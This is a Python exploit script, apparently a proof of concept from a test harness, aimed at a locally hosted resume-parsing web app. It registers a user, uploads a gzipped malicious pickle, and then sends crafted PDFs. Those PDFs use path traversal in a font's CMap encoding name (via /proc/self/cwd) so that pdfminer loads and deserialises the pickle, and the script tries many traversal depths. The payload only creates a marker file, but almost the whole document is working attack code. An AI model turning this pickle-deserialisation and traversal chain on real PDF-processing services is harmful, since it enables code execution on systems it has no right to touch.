#!/usr/bin/env python3
import sys
import os
import pickle
import gzip
import struct
import time
import io
import urllib.request
import urllib.parse
import http.cookiejar

BASE = "http://127.0.0.1:8000"
BENIGN = "--benign" in sys.argv

# Wait for server
for i in range(30):
    try:
        urllib.request.urlopen(BASE + "/", timeout=2)
        break
    except Exception:
        time.sleep(0.5)

cj = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))

def do_request(url, data=None, content_type=None):
    req = urllib.request.Request(url, data=data)
    if content_type:
        req.add_header("Content-Type", content_type)
    return opener.open(req, timeout=10)

# Register
reg_data = urllib.parse.urlencode({"username": "exploiter", "email": "exp@exp.com", "password": "Password1"}).encode()
do_request(BASE + "/register", reg_data, "application/x-www-form-urlencoded")

# Login
login_data = urllib.parse.urlencode({"email": "exp@exp.com", "password": "Password1"}).encode()
resp = do_request(BASE + "/login", login_data, "application/x-www-form-urlencoded")

def build_multipart(fields, files):
    boundary = b"----WebKitFormBoundary7MA4YWxkTrZu0gW"
    body = b""
    for name, value in fields:
        body += b"--" + boundary + b"\r\n"
        body += f'Content-Disposition: form-data; name="{name}"\r\n\r\n'.encode()
        body += value.encode() + b"\r\n"
    for name, filename, content in files:
        body += b"--" + boundary + b"\r\n"
        body += f'Content-Disposition: form-data; name="{name}"; filename="{filename}"\r\n'.encode()
        body += b"Content-Type: application/octet-stream\r\n\r\n"
        body += content + b"\r\n"
    body += b"--" + boundary + b"--\r\n"
    ct = "multipart/form-data; boundary=" + boundary.decode()
    return body, ct

if BENIGN:
    # Build a minimal valid PDF
    pdf = b"%PDF-1.0\n1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj\n2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj\n3 0 obj<</Type/Page/MediaBox[0 0 612 792]/Parent 2 0 R>>endobj\nxref\n0 4\n0000000000 65535 f \n0000000009 00000 n \n0000000058 00000 n \n0000000115 00000 n \ntrailer<</Size 4/Root 1 0 R>>\nstartxref\n190\n%%EOF"
    body, ct = build_multipart([], [("resume", "benign.pdf", pdf)])
    try:
        resp = do_request(BASE + "/predict", body, ct)
        print(f"{resp.status} {resp.read()[:200]}")
    except urllib.error.HTTPError as e:
        print(f"{e.code} {e.read()[:200]}")
    sys.exit(0)

# === EXPLOIT ===

# Step 1: Create malicious pickle that creates a file in /tmp/vexds_watch/
class Exploit:
    def __reduce__(self):
        return (open, ("/tmp/vexds_watch/pwned", "w"))

pickle_data = pickle.dumps(Exploit(), protocol=2)
gz_data = gzip.compress(pickle_data)

# Step 2: Upload the pickle.gz as a file named "evil.pickle.gz" to uploads/
body, ct = build_multipart([], [("resume", "evil.pickle.gz", gz_data)])
try:
    do_request(BASE + "/predict", body, ct)
except Exception:
    pass

# Step 3: Find pdfminer cmap directory path to calculate traversal
# pdfminer is installed in site-packages, cmap is at pdfminer/cmap/
# The app runs from ats/ directory, uploads/ is ats/uploads/
# We need: from pdfminer/cmap/ -> ats/uploads/evil
# Typical: /usr/lib/python3.x/site-packages/pdfminer/cmap/
# App dir: /app/ats/ or similar
# CMAP_PATH env not set, so first check /usr/share/pdfminer/ (likely doesn't exist)
# Second path: os.path.join(os.path.dirname(pdfminer.__file__), "cmap")
# We need many ../ to get to root then go to app's uploads
# Try absolute-ish path: use enough ../ to reach root

# The CWD is ats/, so uploads/evil.pickle.gz is there
# We need traversal from pdfminer's cmap dir
traversal_name = "../../../../../../../../../proc/self/cwd/uploads/evil"

# Step 4: Build a PDF that triggers CMap loading with our traversal name
# The CMap is referenced through a Font's Encoding or ToUnicode CMap name
# When pdfminer encounters a font with a CMap encoding name, it calls CMapDB.get_cmap(name)
# which calls _load_data(name)

def build_exploit_pdf(cmap_name):
    # Build PDF with a font that references our malicious CMap name
    objects = {}
    
    # Font with CMap encoding
    font_obj = f"<</Type/Font/Subtype/Type0/BaseFont/MalFont/Encoding/{cmap_name}/DescendantFonts[5 0 R]>>"
    cidfont_obj = "<</Type/Font/Subtype/CIDFontType2/BaseFont/MalFont/CIDSystemInfo<</Registry(Adobe)/Ordering(Identity)/Supplement 0>>>>"
    
    # Page with text using the font
    content_stream = b"BT /F1 12 Tf (Hello) Tj ET"
    
    parts = []
    parts.append(b"%PDF-1.4\n")
    offsets = {}
    
    def add_obj(num, content):
        offsets[num] = len(b"".join(parts))
        if isinstance(content, bytes):
            parts.append(f"{num} 0 obj\n".encode())
            parts.append(f"<</Length {len(content)}>>\nstream\n".encode())
            parts.append(content)
            parts.append(b"\nendstream\nendobj\n")
        else:
            parts.append(f"{num} 0 obj\n{content}\nendobj\n".encode())
    
    add_obj(1, "<</Type/Catalog/Pages 2 0 R>>")
    add_obj(2, "<</Type/Pages/Kids[3 0 R]/Count 1>>")
    add_obj(3, f"<</Type/Page/MediaBox[0 0 612 792]/Parent 2 0 R/Resources<</Font<</F1 4 0 R>>>>/Contents 6 0 R>>")
    add_obj(4, font_obj)
    add_obj(5, cidfont_obj)
    add_obj(6, content_stream)
    
    xref_offset = len(b"".join(parts))
    xref = f"xref\n0 7\n0000000000 65535 f \n"
    for i in range(1, 7):
        xref += f"{offsets[i]:010d} 00000 n \n"
    xref += f"trailer<</Size 7/Root 1 0 R>>\nstartxref\n{xref_offset}\n%%EOF"
    parts.append(xref.encode())
    
    return b"".join(parts)

pdf_data = build_exploit_pdf(traversal_name)

# Upload the exploit PDF
body, ct = build_multipart([], [("resume", "exploit.pdf", pdf_data)])
try:
    resp = do_request(BASE + "/predict", body, ct)
    print(f"Response: {resp.status}")
except urllib.error.HTTPError as e:
    print(f"Error: {e.code} {e.read()[:500]}")
except Exception as e:
    print(f"Exception: {e}")

# Also try with different traversal depths and name variations
for depth in range(3, 15):
    tname = "/".join([".."] * depth) + "/proc/self/cwd/uploads/evil"
    pdf_data = build_exploit_pdf(tname)
    body, ct = build_multipart([], [("resume", f"exploit{depth}.pdf", pdf_data)])
    try:
        resp = do_request(BASE + "/predict", body, ct)
    except Exception:
        pass

time.sleep(1)
print("Done")
